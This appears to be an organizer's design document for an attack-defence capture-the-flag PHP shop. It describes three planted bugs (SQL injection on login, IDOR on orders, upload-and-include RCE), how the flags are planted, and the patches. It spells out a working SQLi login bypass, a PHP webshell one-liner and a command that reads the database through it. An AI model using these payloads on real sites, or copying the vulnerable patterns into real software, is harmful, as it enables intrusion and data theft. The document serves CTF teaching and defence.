# Planted vulnerabilities (organizer only)

Do not send this file to players. It is outside `box/`, so it is not copied into team boxes.

All paths are relative to `box/services/shop/`.

## Flags (rotating, from ForcAD)

Flags are **not** in the source. ForcAD generates a fresh flag every round, per team,
per vuln, and the checker plants it at runtime. Players read the source to find the
*bug*; the flag they steal is whatever was planted this round, and it expires after
`flag_lifetime` rounds. Submit with `submit-flag` (it goes to the flag receiver).

Format (set by the `Flag.generate` patch in `scripts/forcad-prepare.sh`):

```
cyberhax\{<vuln label>_<18 digits>\}        regex: cyberhax\{[a-z0-9_]+\}
```

The label is the ForcAD task name, so only the digits change round to round:

| task (scoreboard) | flag each round |
|---|---|
| `5ql1_l0g1n_byp455` | `cyberhax{5ql1_l0g1n_byp455_<18 digits>}` |
| `1d0r_0rd3r5` | `cyberhax{1d0r_0rd3r5_<18 digits>}` |
| `rc3_d3v_n0t3` | `cyberhax{rc3_d3v_n0t3_<18 digits>}` |

Service port is **59972** (`10.60.N.2:59972`).

### how the flag is hidden (all three implemented)

No flag is in the source. Each round the checker plants that round's flag through a normal
feature, and the bug is how an attacker reads it back:

- **idor** -> checker pins the flag to a fixed order id (9873) each round; attacker reads it
  at `/order?id=9873` via the missing ownership check (hint: the spongebob comment).
- **sqli** -> checker saves the flag as its private note; attacker logs in as `admin` via
  the login injection and reads every note at `/admin`.
- **rce** -> checker opens a support ticket whose message is the flag; attacker uploads a
  `.txt` webshell, gets it `include`d, and reads the flag out of `data/shop.db`.

All three `checkers/<vuln>/checker.py` have working `check`/`put`/`get`, tested end to end
(flag planted, stolen via the bug, and still readable by the owner after a correct patch).

## 1. SQL injection on login (IMPLEMENTED - rotating flag)

**Where:** `POST /login` in `public/index.php`. Both username and password are
concatenated straight into the SQL string (passwords are stored plaintext, so the
password field is injectable too):

```php
"SELECT id FROM users WHERE username = '$username' AND password = '$password'"
```

**Intended exploit:** log in as the seeded `admin` user, then read the admin page.

```
username: admin
password: ' OR '1'='1' --;
```

That makes the WHERE always true and returns the first row (`admin`, id 1). Then open
`/admin`, which is admin-only and lists every user's saved note. One of those notes is
the checker's planted flag, `cyberhax{5ql1_l0g1n_byp455_<digits>}`.

**Flag:** planted at runtime by `checkers/sqli/checker.py`. Each round the checker
registers a normal user and saves the flag as its private note (`/account`). A normal
user can only see their own note; only `admin` sees all of them at `/admin`. The checker
never logs in as admin and never uses `/admin`, so patching the sqli does not break it.

**Patch:** parameterise the login query.

```php
$row = query(
    'SELECT id FROM users WHERE username = ? AND password = ?',
    [$username, $password]
)->fetch();
```

After this, `admin / ' OR '1'='1' --;` is treated as a literal wrong password, so you
can't become admin and `/admin` is unreachable. Verified: unpatched, the admin login
exposes the flag at `/admin`; patched, it fails while the checker still passes.

## 2. IDOR on orders (IMPLEMENTED - rotating flag)

**Where:** `GET /order` in `public/index.php`. It checks that you are logged in, but not
that the order belongs to you.

**Flag:** planted at runtime by `checkers/idor/checker.py`, never in the source. Each round
the checker registers a fresh user, places a normal order with that round's flag
(`cyberhax{1d0r_0rd3r5_<digits>}`) that it reads back in `get` (so SLA is correct across the
10-round lifetime), and also **pins the same flag to the fixed order id 9873** (via
`POST /order/pin`) so attackers always find it at `/order?id=9873`. `get` reads the checker's
own per-round order, not 9873, so overwriting 9873 every round never breaks SLA; and because
`get` doesn't depend on 9873, a griefer blanking 9873 only denies other attackers, it can't
hurt the victim's score.

**Exploit (attacker):** register your own account, log in, then open `/order?id=9873` - the
missing ownership check shows you an order that isn't yours, with the flag in the
"Delivering to:" line. The id is hinted by the `<!-- spongebob's favourite number is 9873 -->`
comment in `views/layout.php` (view-source). Submit it with `submit-flag`.

**Patch:** filter by owner (the checker reads its OWN order, so this does not break it).

```php
$user = require_user();
$order = query(
    'SELECT * FROM orders WHERE id = ? AND user_id = ?',
    [(int) input($_GET, 'id'), $user['id']]
)->fetch();
```

Verified end to end: unpatched, an attacker reads the planted order; patched, they get
404 while the checker (check/put/get) still passes.

## 3. Unrestricted upload + unsafe include -> RCE (IMPLEMENTED - rotating flag)

Same intended solution as before (upload a webshell, get it `include`d, run commands),
but the flag is now read out of the running service at runtime instead of a static file.

**Where:** the support ticket feature (`/support*`, `views/support_view.php`).

- `POST /support` attaches a file with only a size check - no extension or content check.
- `GET /support/view?id=N` `include`s the attachment if its name ends in `.txt`, so any
  `<?php ?>` in it runs.

**Exploit:**

1. Register and log in (normal account is fine now that registration is back).
2. Submit a ticket with a `.txt` attachment containing:
   ```php
   <?php system($_GET['c']); ?>
   ```
3. Open the ticket with a `c` parameter to run commands. The flag lives in the service's
   database (the checker plants it as a ticket message each round), so read it out:
   ```
   /support/view?id=<id>&c=grep -ao 'cyberhax{[a-z0-9_]*}' data/shop.db
   ```
   giving `cyberhax{rc3_d3v_n0t3_<digits>}`.

**Flag:** planted by `checkers/rce/checker.py` (register -> open a ticket whose message is
the flag). `get` reads its own ticket back the normal way, so patching the upload/include
does not break the checker.

**Heads-up (design choice):** RCE reads the whole sqlite db, which also holds the idor
order addresses and the sqli notes - so RCE on a box yields all three services' flags at
once. ForcAD credits each flag to the right task automatically, and it's realistic (RCE is
king), but it means a box with RCE open leaks everything. If you'd rather keep the three
strictly separate, tell me and I can isolate each task's flag store.

**Patch:** either closes it; do both.

```php
// ticket_create(): allowlist extensions
$ext = strtolower(pathinfo($file['name'], PATHINFO_EXTENSION));
if (!in_array($ext, ['png', 'jpg', 'jpeg', 'gif', 'txt'], true)) { return null; }
```

```php
// support_view.php: print, never include
echo nl2br(e(file_get_contents($path)));
```

## Note on passwords

Passwords are stored plaintext in the `users.password` column on purpose - it makes the
login injectable via the password field and is a fair extra finding. Registration is
enabled so players and the checkers can create normal accounts; `admin` can't be
registered (it already exists) and its password is random and rotated each start, so the
only way into admin is the sqli.

## What the RCE actually gives a player

Code execution from bug 3 runs as the `abc` user, inside whichever team's container the
bug was triggered in - the same user and container that team already has full desktop
access to via their browser session. It is **not** a host breakout and **not** access to
another team's box unless the attacker reached bug 3 on that team's own service (normal
A&D: attack other teams' boxes over the game network, `10.60.N.2:59972`).

Whether it's more than "a shell you already had" depends on things this repo doesn't pin
down yet: whether `abc` has passwordless sudo in this webtop version (README's
"known gaps" list flags this), and that every box has `cap_add: [NET_ADMIN]` (for the
desktop firewall script, but it also lets root in a box touch the game network - see
`compose.yml`'s comments). If `abc` can sudo, RCE on an opponent's service is a path to
root in their container. Check `box/root/custom-cont-init.d/10-firewall` and the webtop
image's default sudoers before the event if that matters to you; drop `NET_ADMIN` and
`10-firewall` from `compose.yml` if you don't want root-in-a-box to reach the game
network at all.
